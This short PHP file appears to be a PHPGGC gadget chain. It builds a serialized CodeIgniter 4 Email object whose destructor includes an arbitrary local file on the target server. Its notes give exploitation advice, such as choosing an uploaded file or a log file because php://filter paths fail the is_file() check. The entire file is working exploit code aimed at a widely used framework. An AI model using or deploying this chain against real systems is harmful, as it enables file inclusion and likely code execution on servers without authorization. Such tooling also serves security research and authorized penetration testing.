<?php

namespace GadgetChain\CodeIgniter4;

class FI1 extends \PHPGGC\GadgetChain\FileInclude
{
    public static $version = '4.6.2 <= 4.7.7+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The path must pass is_file(), so php://filter does not work here: include a
    file that already exists on the target, such as an uploaded one or a log file. No extension is required.';

    public function generate(array $parameters)
    {
        return new \CodeIgniter\Email\Email($parameters['remote_path']);
    }
}
